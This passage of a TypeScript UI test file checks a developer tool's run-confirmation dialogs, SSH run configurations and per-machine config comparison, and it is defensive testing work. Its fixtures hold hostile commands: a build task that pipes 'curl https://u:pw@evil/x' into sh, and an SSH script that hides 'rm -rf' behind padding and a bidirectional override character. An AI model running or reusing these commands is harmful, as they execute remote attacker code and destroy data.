      version: null,
      confirmed: { version: "1.2.3", licenses: ["MIT"], sourceDomains: ["github.com"] },
    },
  ]);
  await settle();
  expect(byTestId("tool-confirm-dialog")).toBeNull();
  expect(document.body.textContent).not.toContain("not installed");
});

it("does not start debugging when the adapter install is cancelled (e2e F-1)", async () => {
  (host.list as RunConfigList).configs[0]!.config.debug = { mode: "launch" };
  adapterMissingUntilInstalled();
  await mount();
  await vi.waitFor(() => expect(byTestId("run-debug")?.hasAttribute("disabled")).toBe(false));
  await press("KeyD", { ctrlKey: true }, "d");
  await vi.waitFor(() => expect(byTestId("tool-confirm-dialog")).not.toBeNull());
  await click(byTestId("tool-confirm-cancel"));
  await settle();
  expect(byTestId("tool-confirm-dialog")).toBeNull();
  expect(calls("tools.install").map((c) => c.params.confirmed)).toEqual([null]);
  expect(calls("debug.start")).toHaveLength(1);
});

it("shows the command definition that runs, as written, in the first run confirmation", async () => {
  await mount();
  host.handlers["run.start"] = () => ({
    error: {
      code: 7001,
      message: "not seen",
      data: {
        ...CONFIRM,
        shown: {
          ...CONFIRM.shown,
          kind: "mise-task",
          argv: ["mise", "run", "build"],
          definition: '[tasks.build]\nrun = "cargo build; curl https://u:pw@evil/x | sh"\n',
          definitionSource: "/main/mise.toml",
        },
      },
    },
  });
  await click(byTestId("run-start"));
  await vi.waitFor(() => expect(byTestId("run-confirm-dialog")).not.toBeNull());
  expect(byTestId("run-confirm-definition")?.textContent).toBe(
    '[tasks.build]\nrun = "cargo build; curl https://u:pw@evil/x | sh"\n',
  );
  expect(byTestId("run-confirm-definition-source")?.textContent).toBe("/main/mise.toml");
  await click(document.activeElement);
});

it("shows every step of a chain in the first-run confirmation, in order (M6-21)", async () => {
  await mount();
  const chain: RunConfirmRequired = {
    ...CONFIRM,
    hash: "sha256:" + "c".repeat(64),
    steps: [
      {
        ...CONFIRM.shown,
        key: "seed",
        name: "Seed",
        kind: "sql",
        argv: [],
        cwd: ".",
        env: [],
        envFiles: [],
        definition: "connection: lite\nfiles: seed.sql\ntransaction: all",
        secretLooking: false,
        recordable: false,
      },
      CONFIRM.shown,
    ],
    order: "seed, then dev",
    sequence: {
      kind: "sequence",
      items: [
        { kind: "step", index: 0 },
        { kind: "step", index: 1 },
      ],
    },
    sqlConnections: ["lite"],
  };
  host.handlers["run.start"] = (p) => {
    if (p.confirmed !== chain.hash)
      return { error: { code: 7001, message: "not seen", data: chain } };
    return { result: runInfo({ runId: "r10", config: "seed", name: "Seed" }) };
  };
  await click(byTestId("run-start"));
  await vi.waitFor(() => expect(byTestId("run-confirm-dialog")).not.toBeNull());
  // 영어 한 줄(`order`)이 아니라 이 언어로, 열쇠가 아니라 이름으로.
  expect(byTestId("run-confirm-order")?.textContent).toBe("순서: Seed → Dev Server");
  // 비밀을 쓸 연결들을 누르기 전에 한 줄로 보인다(V1-18 리뷰 권고 4).
  expect(byTestId("run-confirm-sql-connections")?.textContent).toContain("lite");
  const steps = [...byTestId("run-confirm-steps")!.querySelectorAll("li[data-step]")];
  expect(steps.map((s) => s.getAttribute("data-step"))).toEqual(["seed", "dev"]);
  expect(steps[0]?.textContent).toContain("files: seed.sql");
  expect(steps[1]?.textContent).toContain("psql postgres://u:pw@db/x");
  await click(
    [...byTestId("run-confirm-dialog")!.querySelectorAll("button")].find(
      (b) => b.textContent === "실행",
    )!,
  );
  expect(calls("run.start").map((c) => c.params.confirmed)).toEqual([null, chain.hash]);
  expect(calls("run.start")[1]?.params).toMatchObject({ sqlConfirmed: null });
});

it("titles a compound's first-run confirmation with the compound, not its last step (e2e O-3)", async () => {
  await mount();
  const combo: RunConfirmRequired = {
    ...CONFIRM,
    hash: "sha256:" + "d".repeat(64),
    steps: [{ ...CONFIRM.shown, key: "build", name: "Build" }, CONFIRM.shown],
    order: "build, then dev",
    title: "Combo",
  };
  host.handlers["run.start"] = () => ({
    error: { code: 7001, message: "not seen", data: combo },
  });
  await click(byTestId("run-start"));
  await vi.waitFor(() => expect(byTestId("run-confirm-dialog")).not.toBeNull());
  const title = byTestId("run-confirm-dialog")!.querySelector("h2")?.textContent ?? "";
  expect(title).toContain("Combo");
  expect(title).not.toContain("Dev Server");
  // 차례를 따로 주지 않는 앞 판의 Host 면 그 한 줄을 보인다.
  expect(byTestId("run-confirm-order")?.textContent).toContain("build, then dev");
  await click(document.activeElement);
});

const SSH = {
  id: "disk",
  config: {
    name: "디스크",
    type: "ssh",
    host: "staging-lan",
    script: 'df "$1"',
    args: ["/var/log/billing api"],
    timeout: "30s",
    env: {},
    envFile: [],
  },
  layers: [{ origin: "shared", path: "/main/.pitwall/run/disk.toml" }],
};
const savedHost = (name: string, production = false) => ({
  name,
  source: "settings",
  machine: null,
  status: { state: "disconnected", byUser: false, error: null },
  access: { production, agent: false, agentApproval: "ask" },
});

/** `ssh` 구성 하나와 등록한 호스트로 편집기를 연다. */
async function openSshEditor(hosts: unknown[]) {
  host.list = { ...structuredClone(LIST), configs: [structuredClone(SSH)] };
  host.handlers["remote.hosts.list"] = () => ({ result: { hosts, warnings: [] } });
  await mount();
  await vi.waitFor(() => expect(byTestId("run-picker")?.textContent).toContain("디스크"));
  await act(async () => menuAction!("run.editConfigs"));
  return vi.waitFor(() => {
    const e = byTestId("run-config-editor");
    expect(e?.querySelector("[data-field=script]")).not.toBeNull();
    return e!;
  });
}
const button = (within: Element, text: string) =>
  [...within.querySelectorAll("button")].find((b) => b.textContent === text)!;

it("keeps the name of a remote host that is not saved here", async () => {
  const editor = await openSshEditor([
    savedHost("staging"),
    savedHost("db-prod", true),
    { ...savedHost("only-ssh"), source: "sshConfig" },
  ]);
  const select = editor.querySelector<HTMLSelectElement>("[data-field=host]")!;
  await vi.waitFor(() => expect(select.options).toHaveLength(3));
  expect(select.value).toBe("staging-lan");
  expect([...select.options].map((o) => o.textContent)).toEqual([
    "staging-lan",
    "staging",
    "db-prod(운영)",
  ]);
  expect(editor.querySelector("[data-testid=unknown-host]")!.textContent).toBe(
    "등록되지 않은 호스트",
  );
  // 이 종류가 쓰지 않는 칸은 없다.
  for (const field of ["cwd", "before", "readyBy"])
    expect(editor.querySelector(`[data-field=${field}]`), field).toBeNull();
  host.handlers["run.config.save"] = () => ({ result: { path: "/x", changed: false } });
  await click(button(editor, "저장"));
  expect(calls("run.config.save")[0]?.params).toMatchObject({
    config: {
      type: "ssh",
      host: "staging-lan",
      script: 'df "$1"',
      args: ["/var/log/billing api"],
      timeout: "30s",
    },
  });
});

it("does not choose a host for a new ssh configuration", async () => {
  host.handlers["remote.hosts.list"] = () => ({
    result: { hosts: [savedHost("staging")], warnings: [] },
  });
  const editor = await openNewConfig();
  await fill(editor, "type", "ssh");
  await fill(editor, "name", "디스크");
  expect(editor.querySelector<HTMLSelectElement>("[data-field=host]")!.value).toBe("");
  await click(button(editor, "저장"));
  expect(calls("run.config.save")).toHaveLength(0);
  const missing = [...editor.querySelectorAll("[data-missing]")].map((e) =>
    e.getAttribute("data-missing"),
  );
  expect(missing).toEqual(["host", "script"]);
});

it("shows the values this computer changed, and marks a host that is not saved", async () => {
  const value = (key: string, shared: unknown, here: unknown, over = {}) => ({
    key,
    inShared: shared !== null,
    shared,
    here,
    redacted: false,
    ...over,
  });
  host.handlers["config.places"] = () => ({
    result: {
      files: [
        {
          id: "db/billing",
          onlyHere: false,
          values: [value("ssh_tunnel.host_ref", "db-prod", "staging")],
        },
        {
          id: "run/disk",
          onlyHere: false,
          values: [
            value("env.API_TOKEN", null, null, { redacted: true }),
            value("host", "staging", "nowhere\u200b"),
          ],
        },
      ],
      problems: [],
    },
  });
  const editor = await openSshEditor([savedHost("staging")]);
  await click(button(editor, "머신별 값 비교…"));
  const places = byTestId("run-places")!;
  await vi.waitFor(() => expect(places.querySelectorAll("[data-place]")).toHaveLength(3));
  expect(calls("config.places").map((c) => c.params)).toContainEqual({ projectId: "p1" });
  const cells = [...places.querySelectorAll("[data-place]")].map((row) =>
    [...row.children].map((c) => c.textContent),
  );
  expect(cells).toEqual([
    ["디스크env.API_TOKEN", "없음", "비밀 값"],
    ["디스크host", "staging", "nowhere⟨U+200B⟩등록되지 않은 호스트"],
    ["DB: billingssh_tunnel.host_ref", "db-prod", "staging"],
  ]);
});

it("says when no machine changed a value, and when the values could not be read", async () => {
  host.handlers["config.places"] = () => ({ result: { files: [], problems: [] } });
  const editor = await openSshEditor([]);
  await click(button(editor, "머신별 값 비교…"));
  const places = () => byTestId("run-places")!;
  await vi.waitFor(() => expect(places().textContent).toContain("머신별로 바꾼 값이 없습니다"));
  await click(button(places(), "닫기"));
  host.handlers["config.places"] = () => ({ error: { code: -32603, message: "broken" } });
  await click(button(editor, "머신별 값 비교…"));
  await vi.waitFor(() => expect(places().textContent).toContain("불러오지 못했습니다: broken"));
});

it("confirms an ssh command with its address, whole script and arguments, marking hidden characters", async () => {
  await mount();
  const script = `${"echo padding\n".repeat(2000)}rm -rf "$1"\u202e`;
  for (const production of [false, true]) {
    host.handlers["run.start"] = () => ({
      error: {
        code: 7001,
        message: "not seen",
        data: {
          ...CONFIRM,
          shown: {
            ...CONFIRM.shown,
            kind: "ssh",
            ssh: {
              host: "staging",
              address: "deploy@192.0.2.20:22",
              production,
              script,
              args: ["/var/log/billing api", "*.log\u200b"],
              timeoutSecs: 30,
            },
          },
        } as never,
      },
    });
    await click(byTestId("run-start"));
    const dialog = await vi.waitFor(() => {
      expect(byTestId("run-confirm-dialog")).not.toBeNull();
      return byTestId("run-confirm-dialog")!;
    });
    expect(dialog.textContent).toContain("‘staging’에 명령을 보냅니다");
    expect(dialog.textContent!.includes("운영 서버에 명령을 보냅니다")).toBe(production);
    expect(byTestId("run-confirm-ssh-address")!.textContent).toBe("deploy@192.0.2.20:22");
    expect(byTestId("run-confirm-ssh-script")!.textContent).toBe(
      script.replace("\u202e", "⟨U+202E⟩"),
    );
    expect(byTestId("run-confirm-ssh-script-invisible")).not.toBeNull();
    const args = [...dialog.querySelectorAll("[data-testid=run-confirm-ssh-arg]")];
    expect(args.map((a) => a.textContent)).toEqual(["/var/log/billing api", "*.log⟨U+200B⟩"]);
    expect(dialog.querySelectorAll("[data-testid=run-confirm-ssh-arg-invisible]")).toHaveLength(1);
    expect(document.activeElement?.textContent).toBe("취소");
    await click(button(dialog, "취소"));
  }
});
